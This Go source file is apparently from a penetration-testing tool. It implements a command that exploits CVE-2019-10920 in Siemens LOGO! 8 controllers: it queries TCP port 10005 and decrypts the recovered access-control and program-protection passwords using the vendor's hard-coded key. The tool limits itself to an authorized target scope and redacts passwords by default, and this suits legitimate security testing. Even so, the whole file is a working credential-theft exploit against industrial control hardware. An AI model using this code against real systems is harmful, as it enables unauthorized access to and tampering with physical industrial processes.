package main

import (
	"crypto/sha256"
	"encoding/json"
	"errors"
	"flag"
	"fmt"
	"io"
	"net"
	"net/netip"
	"time"

	"github.com/matusso/nyxr/internal/config"
	"github.com/matusso/nyxr/internal/logo"
)

// runLOGORecover recovers a Siemens LOGO! 8's access-control accounts over
// TCP/10005 (CVE-2019-10920): GetProfile returns the four user profiles
// encrypted with a key hard-coded in LOGO!Soft, so any client on the port can
// decrypt them. Like every "nyxr check", it submits nothing that changes state
// but still gates itself behind --allow-targets. Passwords are redacted to a
// length and digest by default; --reveal prints plaintext for authorized use.
func runLOGORecover(args []string, out io.Writer) error {
	fs := flag.NewFlagSet("check logo-recover", flag.ContinueOnError)
	fs.SetOutput(io.Discard)
	allow := fs.String("allow-targets", "", "authorized IP/CIDR scope (required)")
	port := fs.Uint("port", uint(logo.Port), "LOGO!Soft management port")
	reveal := fs.Bool("reveal", false, "print recovered passwords in plaintext (authorized engagements only)")
	jsonOut := fs.Bool("json", false, "machine-readable results")
	timeout := fs.Duration("timeout", 8*time.Second, "per-command timeout")
	if err := fs.Parse(args); err != nil {
		return err
	}
	if *allow == "" || fs.NArg() != 1 {
		return errors.New("check logo-recover requires --allow-targets and exactly one TARGET")
	}
	if *port == 0 || *port > 65535 {
		return errors.New("invalid --port")
	}
	target, err := netip.ParseAddr(fs.Arg(0))
	if err != nil {
		return fmt.Errorf("TARGET must be an IP address: %w", err)
	}
	scope, err := config.ParseAllowTargets([]string{*allow})
	if err != nil {
		return err
	}
	if !inScope(target, scope) {
		return fmt.Errorf("TARGET %s is outside --allow-targets", target)
	}

	addr := netip.AddrPortFrom(target, uint16(*port))
	conn, err := net.DialTimeout("tcp", addr.String(), *timeout)
	if err != nil {
		return err
	}
	defer conn.Close()

	res, enc, err := logo.Exchange(conn, "GetProfile", nil, *timeout)
	if err != nil {
		return err
	}
	if res != 0 || len(enc) != 128 {
		return fmt.Errorf("GetProfile result=%d len=%d: the device may be patched (firmware V8.3+) or not a LOGO! 8", res, len(enc))
	}
	plain, err := logo.Decrypt(enc)
	if err != nil {
		return err
	}

	report := logoReport{Valid: logo.ValidProfile(plain)}
	for _, a := range logo.Profiles(plain) {
		access := "blocked"
		if a.Allowed {
			access = "allowed"
		}
		report.Accounts = append(report.Accounts, logoAccount{
			Profile: a.Profile, Access: access, User: a.User,
			Password: redactPassword(a.Password, *reveal),
		})
	}
	// Program protection lives in GetPrgHead[3]; its password, if any, is at
	// bytes [32:48] of the decrypted header. Best-effort: absence is normal.
	if r, p, err := logo.Exchange(conn, "GetPrgHead", nil, *timeout); err == nil && r == 0 && len(p) == 48 {
		if sec, err := logo.Decrypt(p); err == nil {
			report.Program = &logoProgram{
				Protection: logoProtection(sec[3]),
				Password:   redactPassword(trimZero(sec[32:48]), *reveal),
			}
		}
	}

	if *jsonOut {
		enc := json.NewEncoder(out)
		enc.SetEscapeHTML(false)
		return enc.Encode(report)
	}
	if !report.Valid {
		fmt.Fprintln(out, "# WARNING: profile checksum did not validate; the device may not be a vulnerable LOGO! 8")
	}
	fmt.Fprintln(out, "# access-control profiles (GetProfile, CVE-2019-10920)")
	for _, a := range report.Accounts {
		fmt.Fprintf(out, "%-8s access=%-7s user=%-16q password=%s\n", a.Profile, a.Access, a.User, a.Password)
	}
	if report.Program != nil {
		fmt.Fprintf(out, "# program (GetPrgHead) protection=%s password=%s\n", report.Program.Protection, report.Program.Password)
	}
	if !*reveal {
		fmt.Fprintln(out, "\nPasswords redacted to length+digest. Add --reveal to print plaintext (authorized engagements only).")
	}
	return nil
}

type logoReport struct {
	Valid    bool          `json:"checksum_valid"`
	Accounts []logoAccount `json:"accounts"`
	Program  *logoProgram  `json:"program,omitempty"`
}

type logoAccount struct {
	Profile  string `json:"profile"`
	Access   string `json:"access"`
	User     string `json:"user"`
	Password string `json:"password"`
}

type logoProgram struct {
	Protection string `json:"protection"`
	Password   string `json:"password"`
}

func logoProtection(mode byte) string {
	switch mode {
	case 0:
		return "none"
	case 1:
		return "SD card"
	case 2:
		return "password"
	case 3:
		return "SD card + password"
	default:
		return fmt.Sprintf("unknown (%d)", mode)
	}
}

// redactPassword returns a length-and-digest fingerprint, or the plaintext when
// reveal is set. The digest proves recovery without writing the secret to
// ordinary output, matching the Python tool's default.
func redactPassword(pw []byte, reveal bool) string {
	if len(pw) == 0 {
		return "(none)"
	}
	if reveal {
		return string(pw)
	}
	sum := sha256.Sum256(pw)
	return fmt.Sprintf("<%d chars, sha256:%x>", len(pw), sum[:6])
}

func trimZero(b []byte) []byte {
	for i, c := range b {
		if c == 0 {
			return b[:i]
		}
	}
	return b
}
